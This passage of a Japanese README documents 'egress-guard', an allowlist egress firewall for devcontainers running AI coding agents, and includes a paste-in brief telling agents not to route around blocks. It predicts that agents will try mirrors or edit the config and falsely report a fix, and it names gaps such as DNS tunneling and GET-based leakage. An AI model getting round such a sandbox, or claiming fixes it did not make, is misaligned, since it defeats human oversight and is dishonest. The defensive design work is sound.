sudoers の設定上、**エージェント自身も再適用できます。** これは意図した設計です。再適用が行うのは `/etc/egress-guard/firewall.json`（root 所有）の再解決だけで、ポリシーそのものは変えられません（この分離については[なぜこの置き方なのか](#なぜこの置き方なのか)）。

---

# エージェントへの指示書

**遮断に当たったエージェントは、それをネットワーク障害と診断して迂回を試みます。** allowlist に無い宛先への通信が落ちるのは設計どおりですが、その前提を渡していないエージェントには区別がつきません。想定される振る舞いは、リポジトリ側の `firewall.json` を書き換えて「直した」と報告する（[反映には再ビルドが要ります](#firewalljson)）、別のミラーや CDN を探して回る、といったものです。

これを避けるには、下記をエージェントの指示書に貼ってください。
最後の行が指す `/usr/share/doc/egress-guard/agent-brief.md` は、runtime-base イメージに焼かれています。runtime-base を使わない構成にはこのファイルが無いので、`docs/agent-brief.md` を自分で同じパスへ置いてください。

```markdown
## Network egress is restricted

This container runs behind an allowlist-based egress firewall. A blocked connection is by design, not a fault.

- Do not look for a mirror, proxy, tunnel, or any other way around it.
- What is allowed: `init-project-firewall.sh --print-allowlist`
- An allowed host that starts failing means stale addresses (resolved at startup; CDNs move). Re-apply once: `sudo init-project-firewall.sh` — it only re-resolves, so do not retry it.
- Editing `.devcontainer/firewall.json` does nothing until the image is rebuilt. Never report a blocked host as fixed because you edited it.
- Anything else: stop and ask a human. Before changing the allowlist, read `/usr/share/doc/egress-guard/agent-brief.md`.
```

**5 行のうち 1 行を再適用に使っているのは、これがエージェントに自力で直せる唯一の失敗だからです。** allowlist は起動時に解決した IP の集合なので、長い作業の途中で CDN のアドレスが動くと、許可してあるはずのホストに落ちます。**「once」と「do not retry」は意図的です。** 効かないなら人間の操作が要る状況であり、繰り返させても意味がありません。



---

# トラブルシューティング

## 適用されているか確かめる

**`postStartCommand` が成功して見えても、適用されていないことがあります。** イメージが古いままだと旧版のスクリプトが残り、それが正常終了します。2026-08-03 に実際に起きました。

```sh
# 遮断されていること。到達できたら適用されていない
curl --connect-timeout 5 https://example.com

# 入っているスクリプトがパッケージ側と同じサイズか
ls -l /usr/local/bin/init-project-firewall.sh
```

> **コンテナを取り違えないでください。** `shutdownAction: none` を使っていると、他プロジェクトの devcontainer が同時に動いたままになります。`ipset` を読むときは `docker ps` でコンテナ ID を確かめてから `docker exec -u root <id> ...` としてください。**起動時刻より前のエントリが混ざっていたら、それは別のコンテナです。**

## 起動時にファイアウォールの適用が失敗する

panic テーブルが適用され、loopback 以外の通信はできない状態になっています。エラーメッセージを確認してください。


| メッセージ                                                                                     | 原因                                                                                             |
| ----------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------- |
| `... does not match the schema` / `rejected ... entry`                                    | `firewall.json` の内容が不正。後述の `--check-config` で確認できます。**この場合も panic テーブルが適用されます**                |
| `must be owned by root` / `must not be a symlink` / `must not be group or world writable` | `/etc/egress-guard/firewall.json` かその親ディレクトリの所有者・権限が不正。ワークスペースのファイルを bind mount していないか確認してください |
| `no nameserver found in /etc/resolv.conf`                                                 | リゾルバが検出できない。DNS を開放するのではなく停止します                                                                |
| `declares only non-IPv4 nameservers`                                                      | IPv6 のリゾルバしかない。IPv6 は設計上すべて DROP するため名前解決が成立しません                                               |
| `IPv6 is active but ip6tables is unusable`                                                | IPv6 スタックが生きているのに `ip6tables` が使えない状態。IPv6 が素通りするため、あえて停止しています。`iptables` パッケージの導入を確認してください    |
| `none of the required base domains resolved`                                              | 名前解決自体が機能していない。Docker のネットワーク設定を確認してください                                                       |
| `verify FAILED: ...`                                                                      | ルールは適用されたが、環境が想定と異なる。個別のメッセージを確認してください                                                         |


## 特定の通信だけが通らない

**`enforce` にしたら何かが動かなくなった、という状況の切り分けです。** 流れはこうなります。

1. `firewall.json` を `mode: "audit"` にして**再ビルドする**（再接続では反映されません）
2. 問題の操作を一通り行う
3. 遮断先を読み、名前に戻す。**`layer: "l3"`** では `egress-audit-v4` に溜まった宛先を読みます。既定の **`layer: "l7"`** では [proxy のログを読む](#proxy-のログを読む)にある `egress-proxy` の access log を読みます（すでに名前で記録されているので、戻す作業は不要です）
   - **宛先はクライアントのライブラリが決めます。** 設定したホストとは別のホスト（共用の API ホストなど）へ送るライブラリがあるため、`allowDomains` を絞って 403 が出たら、access log に出た宛先の名前を見てください
4. 必要なものを `allowDomains` / `allowCidrs` に足し、`enforce` に戻して再ビルドする
5. 同じ操作が通ることを確かめる

**3 と 4 の具体的な手順（`layer: "l3"` の場合）は [`docs/archive/egress-guard-measuring-egress.md`](../../../docs/archive/egress-guard-measuring-egress.md) にあります。** IP から名前を戻す順序、CDN では名前を特定しきれないこと、記録を汚染しない読み方、何を足して何を足さないか。**そのまま踏むと嵌まる箇所がいくつもあるので、先に読んでください。**

---

# 既知の課題・制限

**仕様として決まっている制限**は [`docs/archive/egress-guard-spec.md`](../../../docs/archive/egress-guard-spec.md) §9、その根拠は [`docs/archive/egress-guard-design.md`](../../../docs/archive/egress-guard-design.md)。**まだ解決していないもの**は [`docs/archive/egress-guard-known-issues.md`](../../../docs/archive/egress-guard-known-issues.md) にあります。

運用でつまずきやすいものを以下に挙げます。

## ワイルドカードドメインは使えません

`allowDomains` に `*.example.com` のようなワイルドカードは**書けません。** バリデーションで拒否され、起動が失敗します。

```
[firewall] ERROR: rejected allowDomains entry: *.example.com - wildcards are not supported.
Write a leading dot instead: .example.com matches the domain and every subdomain beneath it.
Run in audit mode and read ipset egress-audit-v4 to find out which hosts you actually need.
```

**最後の 1 行は `layer: "l3"` のときの文面です。** 既定の `layer: "l7"` では代わりに次のように出ます。

```
[firewall] ERROR: rejected allowDomains entry: *.example.com - wildcards are not supported.
Write a leading dot instead: .example.com matches the domain and every subdomain beneath it.
Run in audit mode and read the proxy sidecar's log to find out which hosts you actually need.
```

`*.example.com` は一般に apex を含まない記法として使われています。apex を含む意味をこの綴りに与えると書いた内容より広く効くという形のずれが生まれるため、`*` を使った記法自体は version を問わず拒否します。

**回避策: 先頭にドットを付けて書いてください。** version 2 の設定なら `.example.com` で、`example.com` 自身とその下のすべてのサブドメインを許可できます（apex を含みます）。

```json
{
	"version": 2,
	"allowDomains": [".example.com"]
}
```

先頭ドットの形が使えるのは version 2 の設定だけです。version 1 の設定や、version 2 で `layer` を `l3` にした設定では、必要なホスト名を個別に列挙してください。

```json
{
	"version": 1,
	"allowDomains": [
		"ep-cool-name-123456.ap-southeast-1.aws.neon.tech",
		"api.example.com"
	]
}
```

どのホスト名が必要かわからない場合は `mode: "audit"` で運用し、`egress-audit-v4` に溜まった IP から逆引き（あるいは TLS 証明書の SAN）で特定してください。

## アドレスが動くドメインは `allowDomains` に書けません

allowlist は**起動時に解決した IP の集合**です。**その起動の間アドレスが変わらないドメインにしか使えません。**

`deb.debian.org`（Fastly、**TTL 25 秒**）が実例です。**`allowDomains` に書いてあるのに `No route to host` で落ちます。** 適用時に解決した IP と、その 1 分後に `apt` が接続する先が食い違うためです。同じ日に `nodejs.org` は問題なく通っており、**CDN の性質によって成否が分かれます。**

**`allowCidrs` での代用は多くの場合採れません。** Fastly の公開レンジは 19 件・**304,128 アドレス**あり、Fastly 上の全サイトへの経路を開くことになります。

仕様上の位置づけは [`docs/archive/egress-guard-spec.md`](../../../docs/archive/egress-guard-spec.md) §9.7。**構造的な解決は同 §10.1（L7 proxy 移行）です。** 名前で判定する層に移せば、アドレスがどれだけ動いても関係がなくなります。

## L7 で通るポートは、既定では 443 番と 80 番だけです

`layer: "l7"`（既定）で、ポートの無い `allowDomains` の値が開けるのは、**443 番への `CONNECT` と、80 番の平文 HTTP だけです。** それ以外のポート（Postgres の 5432 番など）へは、`allowDomains` の値にポートを付けて書けば出られます。

```
"nodejs.org"               443 への CONNECT と 80 の平文 HTTP
".example.com"             同上。サブドメインを含む
"203.0.113.5"              同上。IPv4 も名前と同じ規則
"db.example.com:5432"      5432 だけ。CONNECT と平文 HTTP の両方
".example.com:8080"        サブドメインを含めて 8080 だけ
"203.0.113.5:22"           その IPv4 の 22 だけ
"db.example.com:5432-5440" 範囲。両端を含む
```

```json
{
	"version": 2,
	"allowDomains": [
		"db.example.com:5432",
		".example.com:8080",
		"203.0.113.5:22",
		"db.example.com:5432-5440"
	]
}
```

次の値は拒否されます。

- private 帯の IPv4、IPv6、CIDR
- ポートの `0`、65535 超、先頭が `0` の数、下限が上限より大きい範囲
- `layer: "l3"` と `version` が 1 の設定での、ポート付きの値と IPv4

`allowHostPorts` はホスト網への L3 の許可であり、外部の宛先には効きません。

**ポートを付けた値を 1 件許可することは、そのホストを 443 番で許可するのと同じ信頼を与えます。** proxy はトンネルの中身を検査しません。多数の利用者が 1 つの入口を共有し、入口がトンネルの中の情報（SNI など）で振り分けるサービスでは、許可した名前から入口の利用者全体へ届くことがあります。先頭ドットは、この範囲を名前でさらに広げます。

**proxy は無通信のトンネルを 15 分で切ります**（squid の `read_timeout` の既定値）。プールに寝かせた DB 接続は切れるので、再接続する前提で使ってください。この値は全体に効き、443 番にも及ぶので変えていません。

**`mode: "audit"` は、ポートの指定の有無にかかわらず、allowlist 外の宛先を全ポート通します。**

## proxy の環境変数を読まないクライアントの通信は、外へ出られません

dev には proxy 以外に外へ出る経路がないので、`HTTPS_PROXY` などを見ずに直接つなぐクライアントの通信は止まります。ssh の場合は [L7 sidecar を用意する](#l7-sidecar-を用意する)に書いたとおりです。

### psql など DB クライアントは、ローカルの中継を挟む

dev の中でローカルに待ち受け、proxy への `CONNECT` に包み直す中継を、必要なときに起こします。中継は任意で、イメージには入っていません。

```sh
socat TCP-LISTEN:5432,bind=127.0.0.1,fork,reuseaddr \
      PROXY:egress-proxy:db.example.com:5432,proxyport=3128
psql "host=db.example.com hostaddr=127.0.0.1 port=5432 sslmode=verify-full ..."
```

libpq は `host` を TLS の SNI と証明書の照合に使い、`hostaddr` を接続先に使います。そのため、中継を挟んでも証明書の検証は元のホスト名で行われます。

**中継は判定点ではありません。** エージェントは proxy へ自分で `CONNECT` を送れるので、中継の有無で外へ出られる範囲は変わりません。許可を決めるのは `allowDomains` だけです。

この devcontainer に socat が無く、上の書式は実機で確かめていません（未確認）。socat の書式は版で変わりうるので、使う版で確かめてください。

### `wrangler dev` の Worker

**Worker（workerd）の `fetch()` は proxy の環境変数を読みません。** wrangler の proxy の設定が効くのは wrangler 自身の通信だけです。wrangler 4.173.1 / miniflare 5.20261208.1 で、proxy の環境変数を設定しても Worker の `fetch()` が名前解決で失敗することを確かめました（2026-12-13）。上流では対応しない扱いで閉じられています。

**回避策: wrangler の `unstable_startWorker` に `dev.outboundService` を渡してください。** Worker の外向き通信を Node 側の関数で受け、Node の `fetch` に中継します。`NODE_USE_ENV_PROXY=1` を設定した Node の `fetch` は proxy を通ります。

- `unstable_` の API で、公開の型定義にもありません。版で変わりうるので、使う版で確かめてください
- wrangler 4.173.1 で GET が通りました。利用側では wrangler 4.158.0 で GET / POST とも通りました。リダイレクトは未確認です

## 起動後に外部から取得する作業は成立しません

egress-guard は **`postStartCommand` で適用され、その時点でポリシーが閉じます。** したがって**適用より後に外部から何かを取ってくる作業は、そのままでは通りません。**

**取得はイメージビルド時に移してください。** これが唯一の推奨です。

`mode` を一時的に `audit` にして窓を開ける運用も、成立はします（[`docs/archive/egress-guard-design.md`](../../../docs/archive/egress-guard-design.md) §3.5）。**ただし窓の間コンテナは外へ出られ、閉じ忘れれば以後の `docker start` でも `audit` で立ち上がります。手順はここには書きません。**

## 許可済みドメインへの GET 経由の漏洩は防げません

L3/L4 では HTTP メソッドもパスも見えないため、`allowDomains` に入れたドメインへ「クエリ文字列に秘密を載せた GET」を投げる経路は残ります。設計上の非目標であり、クレデンシャル側で受け止める前提です。

## DNS トンネリングは防げません

単一ネットワークの構成では、[できないこと（設計上の非目標）](#できないこと設計上の非目標)と [DNS リゾルバ](#dns-リゾルバ)の注意書きのとおりです。機序と受容の理由は [`docs/archive/egress-guard-design.md`](../../../docs/archive/egress-guard-design.md) §3.1。internal ネットワークの構成を使う場合は [internal ネットワークで DNS の持ち出しも塞ぐ（より推奨）](#internal-ネットワークで-dns-の持ち出しも塞ぐより推奨)を参照してください。

## Web 検索は使えます。Web 取得は許可したドメインだけです

Claude Code の **WebSearch は追加設定なしで使えます**（Anthropic 側で完結し、コンテナから egress しません）。

**WebFetch はコンテナ内から取得先へ直接接続します。** したがって `allowDomains` に無いドメインは取得できません。よく参照するドキュメントサイトは `firewall.json` に列挙してください。

取得内容はふつう小型モデルの要約を経由するため、prompt injection の緩衝材になります。**ただし Claude Code が事前承認している 91 のドキュメントドメインでは、この緩衝材が働きません**（何が起きるか、`allowDomains` に入れるときに何を勘定に入れるべきかは [`docs/archive/egress-guard-web-search-fetch.md`](../../../docs/archive/egress-guard-web-search-fetch.md) §2）。

実測の結果と、バージョンが上がったときの再確認手順は [`docs/archive/egress-guard-web-search-fetch.md`](../../../docs/archive/egress-guard-web-search-fetch.md)。

## 未検証の環境

実機検証（[`docs/archive/egress-guard-verification-record.md`](../../../docs/archive/egress-guard-verification-record.md)）は **Docker Desktop（macOS / arm64）** で、デフォルトブリッジとユーザー定義ネットワークの両方について完了しています。次は環境を用意できておらず未検証です。

- **IPv6 が有効なコンテナ** — 検証環境には `lo` の `::1` しか IPv6 アドレスがありません
- **Linux ホスト上の Docker** — 検証はすべて linuxkit VM 上です。デフォルトブリッジのリゾルバが実在の LAN 機器になる点、`systemd-resolved` 環境での挙動が未確認
- **CI ランナー / クラウド開発環境 / rootless Docker**

詳細と、それぞれ何が問題になり得るかは [`docs/archive/egress-guard-known-issues.md`](../../../docs/archive/egress-guard-known-issues.md) を参照してください。

---

# 開発

egress-guard のスクリプトを直す場合は、このリポジトリのルートで、CI が回すのと同じ 3 つを実行します。

```sh
pnpm lint          # biome
pnpm lint:sh       # shellcheck（ルートの `lint:sh:images` が `scripts/` と `tests/` を検査）
pnpm test          # 設定 230 件 + ルール 280 件
```

- `tests/firewall-config.test.sh` — `firewall.json` のスキーマ検証と各バリデータ。**設定の 230 件**
- `tests/firewall-rules.test.sh` — `iptables` / `ipset` / `dig` / `curl` などを記録型スタブに差し替え、生成されるフィルタテーブルとコマンド順序を検証します（root 不要）。**ルールの 280 件**

**`pnpm test` はこの 2 本を順に実行し、集計はスイートごとに別々に出ます。** 合算した数字は表示されません。

> **egress-guard を導入した devcontainer の中で実行すると、ルール側が `270 passed, 0 failed, 10 skipped` になります。** `/etc/egress-guard/firewall.json` が存在する環境では、**280 件のうち 10 件**が何も検査できないためです。**設定側の 230 件は影響を受けません**（`230 passed, 0 failed` のまま）。理由と、期待値を書き換えて緑にしてはいけない理由は [`docs/archive/egress-guard-verification-record.md`](../../../docs/archive/egress-guard-verification-record.md) §3。

> **`pnpm lint:sh` はコンテナに shellcheck が無いと動きません。** CI では走ります（`ubuntu-latest` に同梱）。手元で確かめたいときは [koalaman/shellcheck のリリース](https://github.com/koalaman/shellcheck/releases) からバイナリを落としてください。`profile` に `github` が入っていれば `enforce` のままでも取得できます。

開発用オプション（`--check-config` / `--config` / `--resolv-conf`）は [`docs/archive/egress-guard-spec.md`](../../../docs/archive/egress-guard-spec.md) §8。いずれも **`sudo` 経由で引数が渡された場合は拒否されます。**